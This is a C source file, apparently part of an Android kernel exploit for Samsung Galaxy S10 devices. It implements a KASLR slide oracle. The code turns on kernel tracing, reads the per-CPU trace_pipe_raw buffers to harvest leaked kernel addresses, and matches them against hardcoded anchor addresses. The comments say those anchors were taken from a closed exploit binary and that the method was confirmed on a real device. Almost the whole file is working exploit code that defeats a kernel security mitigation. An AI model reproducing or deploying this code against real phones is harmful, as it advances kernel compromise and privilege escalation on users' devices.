#define _GNU_SOURCE
#include "util.h"
#include "koffsets.h"

/*
 * KASLR slide oracle (shell-domain, tracefs).
 *
 * The closed s10phys enables tracing + sched_blocked_reason, reads
 * /sys/kernel/tracing/per_cpu/cpu%d/trace_pipe_raw, extracts kernel IPs, and
 * matches them against known link-time anchor addresses. Slide is 32KB aligned.
 *
 * Anchors recovered from the closed binary disassembly:
 *   A0 = 0xffffff80080d63ac
 *   A1 = 0xffffff80081538ec  (A0 + 0x7d540)
 *   A2 = 0xffffff80086bdd00  (A0 + 0x5e7954)
 *   A3 = 0xffffff8008058a6c  (A0 - 0x7d940)
 *
 * On-device validation (SM-G973U1, current boot): samples contain A0+slide
 * and A2+slide for slide=0x48000. A0, A1, and A2 have the same link-time
 * addresses and instructions in all three S10/S10e target kernels. A3 is
 * below _text in all of them and is ignored by the matcher.
 */

static const uint64_t ANCHORS[] = {
    0xffffff80080d63acULL,
    0xffffff80081538ecULL,
    0xffffff80086bdd00ULL,
    0xffffff8008058a6cULL,
};
#define N_ANCHORS (sizeof(ANCHORS)/sizeof(ANCHORS[0]))

static int wr1(const char *path, const char *v) {
    int fd = open(path, O_WRONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    ssize_t r = write(fd, v, strlen(v));
    int e = errno;
    close(fd);
    errno = e;
    return (r == (ssize_t)strlen(v)) ? 0 : -1;
}

int twr(const char *path, const char *val) {
    int fd = open(path, O_WRONLY | O_CLOEXEC | O_CREAT | O_TRUNC, 0600);
    if (fd < 0) return -errno;
    size_t len = strlen(val);
    ssize_t r = write(fd, val, len);
    int e = errno;
    close(fd);
    if (r < 0) return -e;
    return (r == (ssize_t)len) ? 0 : -e;
}

static inline int is_kernel_text(uint64_t v) {
    return (v & 0xfffffff000000000ULL) == 0xffffff8000000000ULL &&
           v >= 0xffffff8008080000ULL && v < 0xffffff800c000000ULL;
}

int get_slide_from_tracefs(uint64_t *slide_out, int *ok_out) {
    *slide_out = 0;
    *ok_out = 0;

    /* Best-effort enable like the binary. */
    (void)wr1("/sys/kernel/tracing/tracing_on", "1");
    (void)wr1("/sys/kernel/tracing/events/sched/sched_blocked_reason/enable", "1");
    usleep(200000);

    uint64_t samples[512];
    int ns = 0;
    uint8_t buf[65536];

    int ncpu = (int)sysconf(_SC_NPROCESSORS_CONF);
    if (ncpu < 1) ncpu = 1;
    if (ncpu > 8) ncpu = 8;

    for (int cpu = 0; cpu < ncpu && ns < (int)(sizeof(samples)/sizeof(samples[0])); cpu++) {
        char path[128];
        snprintf(path, sizeof(path), "/sys/kernel/tracing/per_cpu/cpu%d/trace_pipe_raw", cpu);
        int fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
        if (fd < 0) continue;
        for (int t = 0; t < 24 && ns < (int)(sizeof(samples)/sizeof(samples[0])); t++) {
            ssize_t n = read(fd, buf, sizeof(buf));
            if (n <= 0) {
                usleep(20000);
                continue;
            }
            for (ssize_t off = 0; off + 8 <= n && ns < (int)(sizeof(samples)/sizeof(samples[0])); off += 8) {
                uint64_t v;
                memcpy(&v, buf + off, 8);
                if (is_kernel_text(v)) samples[ns++] = v;
            }
        }
        close(fd);
    }

    uint64_t best_slide = 0;
    int best_count = 0;
    for (int i = 0; i < ns; i++) {
        for (size_t a = 0; a < N_ANCHORS; a++) {
            if (samples[i] < ANCHORS[a]) continue;
            uint64_t delta = samples[i] - ANCHORS[a];
            if (delta > 0x1f8000ULL) continue;
            if (delta & 0x7fffULL) continue;
            int cnt = 0;
            for (int j = 0; j < ns; j++) {
                for (size_t b = 0; b < N_ANCHORS; b++) {
                    if (samples[j] == ANCHORS[b] + delta) { cnt++; break; }
                }
            }
            if (cnt > best_count) {
                best_count = cnt;
                best_slide = delta;
            }
        }
    }

    /* Require at least 2 anchor hits; real boot gave 47. */
    if (best_count >= 2) {
        *slide_out = best_slide;
        *ok_out = 1;
        logx("[slide] %016llx ok=1", (unsigned long long)best_slide);
        return 0;
    }

    logx("[slide] %016llx ok=0", 0ULL);
    return -1;
}
